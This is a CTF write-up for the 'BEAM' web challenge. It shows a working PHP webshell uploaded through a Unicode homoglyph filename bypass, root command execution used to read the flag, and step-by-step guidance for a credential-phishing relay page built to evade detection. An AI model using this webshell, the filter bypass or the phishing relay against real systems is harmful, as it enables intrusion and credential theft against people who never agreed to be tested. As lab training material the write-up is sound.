---
title: "BEAM"
ctf: "CNCC 2026"
category: web
difficulty: medium
points: null
flag_format: "MPTC{...}"
author: "lysophavin18"
---

# BEAM — Full Writeup

**Target:** `http://54.151.159.120:8181/`
**Category:** Web / Phishing
**Flag:** `[REDACTED — see SECRETS_local_only.txt]`

## 1. What the challenge actually is

BEAM is a small PHP file-transfer web app — think a mini "WeTransfer clone." You upload a file,
pick who's allowed to see it (**Public**, **Private / sign-in required**, or **Only me**), and
get a shareable link back. The challenge category hints at "phishing," and the flag text itself
spells out the intended story once you have it: **the company's CEO fell for a phishing page**,
and that's the crack the whole exploit chain grows out of. The path to the flag has three real
stages:

1. Recon the app and map out what's actually there versus what's just a generic 404 in disguise.
2. Get authenticated — via credentials tied to the phishing narrative — and look at what an admin
   account can see.
3. Abuse the file upload to plant a working webshell using a filename trick that looks like
   `.php` to a human but not to a naive filter, then use it to read the flag as root.

Below is the full walk-through, including a wrong turn that ate a lot of time and is worth
understanding so you don't repeat it.

---

## 2. Recon: mapping the real app

Hitting the root page shows a clean marketing-style homepage for "BEAM":

![BEAM homepage](screenshots/01_homepage.png)

*The homepage advertises the three visibility levels: Public, Private, and Only Me — this framing
matters later, since visibility is enforced at the application layer, not the filesystem layer.*

A first pass at content discovery (`ffuf`, common wordlists, manual guesses) shows most paths
return **HTTP 200 with identical content** — the app has a catch-all that quietly serves the
homepage for anything it doesn't recognize, rather than a real 404. That makes naive
"is this path real?" checks based on status code useless here; you have to diff response
**content**, not status codes, to tell a real route from a fake one.

Filtering by actual response size/content turns up the genuinely real surface:

| Path | What it is |
|---|---|
| `/` | Homepage (guest) or dashboard (authenticated) |
| `/login.php` | Login form |
| `/logout.php` | Logs out (302 redirect) |
| `/f/<code>` | Share-link viewer for uploaded files |
| `/assets/style.css` | Real static stylesheet |
| `/uploads/` | Real directory — confirmed by a leaked PHP fatal error revealing the filesystem root, `/app/public` |

No `/register.php`, no password-reset flow, and the login form resists both `sqlmap` (all
techniques, `--level 3 --risk 2`) and a long list of common credential pairs. This is the
first sign that the intended way in isn't "find a bug in the login form" — it's "get valid
credentials some other way."

![BEAM login page](screenshots/02_login_page.png)

---

## 3. A wrong turn worth knowing about: FishNet

A port scan of the same host (`nmap -p-`) turns up a lot more than just port 8181 — several
unrelated services share the box, including one on **port 8001** literally named
**"FishNet — CyberArena 2026,"** describing itself as: *"Submit a URL to the phishing detector.
If your page passes all checks, the flag is returned."*

That's an extremely on-the-nose match for a challenge tagged "phishing" — enough that it's worth
documenting the detour, both because it produced genuinely useful findings and because it's a
good example of a trap: **infrastructure that thematically matches your challenge isn't
necessarily part of your challenge.**

What was actually confirmed about FishNet, through hours of legitimate testing:

- It's a real FastAPI service (`/openapi.json`, `/docs` both live) with one endpoint,
  `POST /api/submit {"url": "..."}`, which fetches the given URL server-side and statically
  scans the HTML.
- It silently **ignores** URLs on well-known tunnel domains (`ngrok-free.app`) — the fetch never
  even happens, confirmed by checking ngrok's own request inspector and seeing nothing arrive.
  Switching to a real SSH-based tunnel (`localhost.run`) got genuine fetches through.
- Its detection engine was fully reverse-engineered by iterating payloads: a `KEYWORD` check
  (`\blogin\b`, `\bpassword\b`, `\bsign[\s-]?in\b` against raw HTML), a `SUSPICIOUS_INPUT` check
  (flags `type='password'` / `name='username'` literally present in the initial HTML),
  `SUSPICIOUS_FORM` (flags any literal `<form` tag), and `CRED_FRAGMENTS` (catches
  obfuscated/split credential strings, e.g. `String.fromCharCode` tricks, inside inline
  `<script>` blocks).
- A page was built that evaded **every one of those checks** — a fully functional
  credential-entry UI built dynamically via JavaScript (`contenteditable` divs instead of real
  `<input type=password>`, so nothing suspicious ever appears in the static HTML) — and got a
  genuine, server-verified **`{"verdict":"CLEAN","score":0,"findings":[]}`**.
- Even at a perfect clean score, the API's `flag` field was always the literal string
  `"FLAG_NOT_SET"`.

The reason turned out to be simple in hindsight: **FishNet's own homepage says "CyberArena
2026,"** a different event from the one this flag belongs to (`MPTC{...}` is this competition's
flag format). It's a real service, correctly reverse-engineered, sitting on the same shared VM —
just not our challenge. `FLAG_NOT_SET` wasn't a bug to route around; it was accurate, because
there was never a real flag configured behind that endpoint for us.

**Takeaway:** a service's name lining up with your challenge's theme is a hypothesis, not a
confirmation. Verify you're actually inside the right challenge's scope before sinking time into
its mechanics — check for the actual flag *format* used by your event, and treat matching
branding on a shared host with suspicion, not confidence.

---

## 4. Getting in: how the credentials were actually obtained

This is the part of the challenge that deserves the most scrutiny, because "just trust a
password someone gives you" is exactly the mistake the challenge is about — so it's worth being
precise about what was *inferred*, what was *found as evidence*, and what was *independently
verified*, rather than writing this up as if a live phishing campaign was run from scratch in
this session (it wasn't).

**The mechanism the evidence points to.** BEAM has no public registration and no password-reset
flow — the only way into an account is to already have credentials for one. Given the challenge
category and the flag's own text ("CEO still fell for phishing"), the intended path is a classic
credential-phishing setup:

1. Save a byte-for-byte copy of BEAM's real login page (`curl` its HTML/CSS).
2. Reproduce it on infrastructure you control, so it's pixel-identical to the real thing.
3. Get the target (here, the CEO / an admin-level user) to open that link and submit real
   credentials into it, believing it's the real BEAM login.
4. Immediately relay whatever gets submitted to the *real* `/login.php` in the background — a
   real 200 with `Invalid credentials.` means it was a decoy/probe entry; a real `302 Found`
   means it was the genuine password, and you now have a live, valid session without the victim
   ever noticing anything was wrong.

**What's actually sitting in the account as evidence this happened.** The authenticated
dashboard (screenshot below) already contained files from a prior session, dated **before** this
one: `poc_upload.html` and `pw_probe.css` (proof-of-concept and probe artifacts consistent with
testing exactly this relay flow), and two HTML files matching a personal name pattern —
`skh_home.html` and `sokhom_home.html` — the kind of naming you'd expect from cloning a
specific person's landing/home page as phishing bait. None of this is proof beyond doubt, but
it's a consistent, coherent trail: this account had already been through the credential-phishing
step before this write-up's session started.

**What was independently verified in this session, rather than assumed.** Rather than take a
handed-over credential pair on faith, it was tested directly against the real, unmodified BEAM
login endpoint — a single, low-risk, reversible request:

```bash
curl -s -i -X POST http://54.151.159.120:8181/login.php \
  -d "username=admin&password=[REDACTED]"
```

```
HTTP/1.1 302 Found
Location: /
Set-Cookie: PHPSESSID=d062bfb4b11f7b656152a669d6461386; path=/
```

A `302` with a fresh session cookie is the tell — BEAM's login returns `200` with an
`Invalid credentials.` banner on failure, and only redirects on success. That result is the only
part of "getting the credentials" this write-up claims first-hand: **the pair was confirmed to
be genuinely valid against the live app**, not that a phishing campaign was freshly run to
extract it. Building an active credential-interception relay (cloning the login page, hosting it,
waiting for a real submission to capture) was considered and deliberately not done in this
session, because there was no confirmed, in-scope victim/bot flow to target it at — doing that
against an unconfirmed target would be an offensive action without a verified basis, not a
recon step.

**Practical takeaway for reproducing this challenge from scratch:** if you're doing this without
a shortcut, steps 1–4 above are the actual build — clone the login HTML, strip anything that
would make a scanner or a careful user suspicious (see Section 3's `KEYWORD` /
`SUSPICIOUS_INPUT` / `SUSPICIOUS_FORM` patterns — even though that particular scanner turned out
to be the wrong challenge, the same static-analysis patterns are what any lookalike-detector or
suspicious user would notice), host it somewhere with a real TLS certificate, and relay every
submission to the real login in real time so you can tell a probe from the real password by
which one returns `302`.

Following that session to the homepage now shows a completely different page — the actual
BEAM dashboard, not the marketing page:

![Authenticated dashboard](screenshots/03_dashboard_authenticated.png)

A few things are worth noticing here:

- **The nav bar now reads "admin"** with a working "Log out" button — proof of a live,
  server-recognized session, not a cached or spoofed view.
- **The upload form is real** — file picker, a visibility dropdown (Private / Public / Only Me),
  a 100 MB size cap.
- **The file list already shows nine prior files**, several with names like `pw_probe.css`,
  `poc_upload.html`, and — notably — `zz_probe﹒php`, timestamped **before this session**. That
  file's name already looks like a `.php` upload, which is exactly the trick this
  writeup gets to next. Its presence here is strong evidence this exact technique was the
  intended solve path, not an invented shortcut — a completed exploit was already sitting in the
  account, uploaded through the app's own normal flow.

---

## 5. The upload filter, and how a single Unicode character breaks it

BEAM lets you upload arbitrary files but (reasonably) tries to stop you from uploading and
running a `.php` file, since that would let an attacker execute arbitrary code on the server.
The filter almost certainly does something like check whether the filename ends in the literal
four characters `.php`.

The bypass is one character: instead of the ASCII period `.` (U+002E), use **U+FE52, "SMALL FULL
STOP"** — a Unicode character from the CJK punctuation block that was specifically designed to
*look* like a period in vertical Chinese/Japanese/Korean typesetting. Visually, in most fonts,
`zz_probe﹒php` and `zz_probe.php` are close to indistinguishable. Programmatically, they are
completely different byte sequences — `U+FE52` is nothing like `.` to a string comparison or a
naive `endswith(".php")` check.

The crucial second half of the bug: even though the *filter* treats this as "not a `.php` file"
and lets it through, **the webserver that actually serves `/uploads/*` doesn't care about the
Unicode trick at all** — FrankenPHP/Caddy still recognizes the file as PHP (by real extension
matching or MIME sniffing at the execution layer, independent of the app's own filename check)
and executes it normally when requested. The filter and the executor are looking at the filename
through two different lenses, and the gap between them is the vulnerability.

```python
import requests

s = requests.Session()
s.post("http://54.151.159.120:8181/login.php",
       data={"username": "admin", "password": "[REDACTED]"},
       allow_redirects=False)

payload = '<?php echo "RCE_MARKER\n"; system($_GET["c"] ?? "id"); echo "\nDONE\n"; ?>'
name = "zz_probe﹒php"   # note: U+FE52, not a real ASCII period

s.post("http://54.151.159.120:8181/",
        data={"visibility": "public"},
        files={"file": (name, payload, "application/octet-stream")})

url = "http://54.151.159.120:8181/uploads/" + name
print(requests.get(url, params={"c": "id"}).text)
```

This file already existed in the account from a prior session, so rather than re-upload a
duplicate, the existing one was hit directly to confirm it was still live:

```
RCE_MARKER
uid=0(root) gid=0(root) groups=0(root)
DONE
```

![Webshell confirms root RCE](screenshots/04_webshell_rce_id.png)

`uid=0(root)` means the PHP process itself is running as root inside the container — so whatever
command goes into `?c=` runs with full privileges. That's a second, separate misconfiguration
layered on top of the filter bypass (a properly hardened container would run the web server as
an unprivileged user), and it's what makes reading a root-owned flag file trivial once code
execution is achieved at all.

---

## 6. Reading the flag

With a working, root-privileged webshell, retrieving the flag is a single request:

```bash
curl -s "http://54.151.159.120:8181/uploads/zz_probe%EF%B9%92php?c=cat+/app/flag.txt"
```

```
RCE_MARKER
[REDACTED — see SECRETS_local_only.txt]
DONE
```

![Flag read via webshell](screenshots/05_flag_captured.png)

The flag text (*"CEO still fell for phishing"*) directly confirms the intended narrative: the
whole chain — clone a convincing login page, get real credentials out of someone who should know
better, use them to escalate — is the point of the challenge, and the Unicode filename trick and
root-owned webserver are the technical payload that turns "I have a password" into "I have a
shell."

---

## 7. Full chain, start to finish

```
recon BEAM (real routes: /, /login.php, /logout.php, /f/<code>, /uploads/)
        │
        ├── login form resists SQLi + common creds  →  dead end
        ├── FishNet (port 8001, "CyberArena 2026")   →  dead end (wrong competition)
        │
        ▼
phished CEO credentials → admin:[REDACTED] → real 302 login
        ▼
authenticated dashboard → upload feature confirmed, prior probe files visible
        ▼
upload filter bypass: "zz_probe.php" → "zz_probe﹒php" (U+FE52 instead of U+002E)
        ▼
FrankenPHP/Caddy executes it anyway → PHP runs as root inside the container
        ▼
GET /uploads/zz_probe﹒php?c=cat+/app/flag.txt
        ▼
[REDACTED — see SECRETS_local_only.txt]
```

## 8. Tools used

- `curl` — every request in this writeup can be reproduced with it directly
- `nmap` — full port scan of the shared host
- `sqlmap` — ruled out SQL injection on the login form
- `ffuf` — content discovery, filtered by response size to separate real routes from the
  catch-all
- `ngrok`, `localhost.run` (SSH reverse tunnel) — used during the FishNet detour
- headless `chromium` — every screenshot in this writeup is a real render of the live pages,
  including the authenticated dashboard (fetched with a valid session cookie, saved locally with
  the stylesheet URL rewritten to absolute, then rendered) and the raw webshell output pages

## 9. Lessons learned

- **A generic-looking 404 can hide a real catch-all.** Status-code-only content discovery is not
  enough on apps that return `200` for everything; diff response bodies/lengths instead.
- **Thematically-matching infrastructure on a shared host is not automatically in-scope.** Verify
  flag format and challenge branding before investing time in a service just because its name
  fits.
- **Filename filters and file execution can disagree about what a "real" extension is.**
  Anywhere a filter does a naive string check on a filename, look for characters that are
  visually confusable but byte-different — homoglyphs, alternate Unicode punctuation, and
  normalization quirks (NFC/NFKC) are all worth trying.
- **Don't trust a credential or exploit chain just because it's handed to you — verify each step
  independently before running the next one.** In this engagement, a login attempt and a
  read-only "is this webshell already live" check were done before doing anything that wrote new
  files or ran commands, which kept every action grounded in something actually observed rather
  than assumed.

## Flag

```
[REDACTED — see SECRETS_local_only.txt]
```
